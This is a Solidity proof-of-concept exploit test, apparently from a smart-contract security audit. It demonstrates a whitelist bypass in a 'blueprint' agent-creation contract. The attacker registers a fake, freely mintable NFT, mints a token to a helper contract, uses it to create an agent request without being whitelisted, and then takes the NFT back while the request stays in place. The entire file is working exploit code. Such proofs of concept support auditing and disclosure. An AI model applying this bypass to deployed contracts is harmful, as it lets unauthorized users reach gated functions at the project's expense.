// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract TempNFT_576_L03_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }

    function transferFrom(address from, address to, uint256 tokenId) external {
        require(ownerOf[tokenId] == from, "not owner");
        require(msg.sender == from, "not sender");
        ownerOf[tokenId] = to;
    }
}

interface IBlueprintAgent_576_L03_r1 {
    function createAgentWithNFT(
        bytes32 projectId,
        string memory base64Proposal,
        address privateWorkerAddress,
        string memory serverURL,
        uint256 tokenId
    ) external returns (bytes32);
}

contract AgentCreator_576_L03_r1 {
    function createAgentWithNFT(
        address blueprint,
        bytes32 projectId,
        string memory base64Proposal,
        address privateWorkerAddress,
        string memory serverURL,
        uint256 tokenId
    ) external returns (bytes32) {
        return IBlueprintAgent_576_L03_r1(blueprint).createAgentWithNFT(
            projectId, base64Proposal, privateWorkerAddress, serverURL, tokenId
        );
    }

    function transferNFT(address nft, address to, uint256 tokenId) external {
        TempNFT_576_L03_r1(nft).transferFrom(address(this), to, tokenId);
    }
}

contract Exploit_576_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        TempNFT_576_L03_r1 nft = new TempNFT_576_L03_r1();
        blueprint.setNFTContractAddress(address(nft));

        vm.prank(attacker);
        AgentCreator_576_L03_r1 creator = new AgentCreator_576_L03_r1();

        uint256 tokenId = 1;
        nft.mint(address(creator), tokenId);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://example.com";

        bytes memory data = abi.encodeWithSelector(
            AgentCreator_576_L03_r1.createAgentWithNFT.selector,
            address(blueprint),
            pid,
            proposal,
            address(0),
            serverURL,
            tokenId
        );

        bool ok = _bypass("nonWhitelistedCreatesAgentViaNFT", address(creator), data);
        assertTrue(ok, "bypass failed");
        assertFalse(blueprint.isWhitelistUser(address(creator)), "creator should not be whitelisted");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(address(creator)) != bytes32(0),
            "agent request not created"
        );

        creator.transferNFT(address(nft), attacker, tokenId);
        assertEq(nft.ownerOf(tokenId), attacker, "NFT not returned");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(address(creator)) != bytes32(0),
            "agent request should persist after NFT return"
        );
    }
}
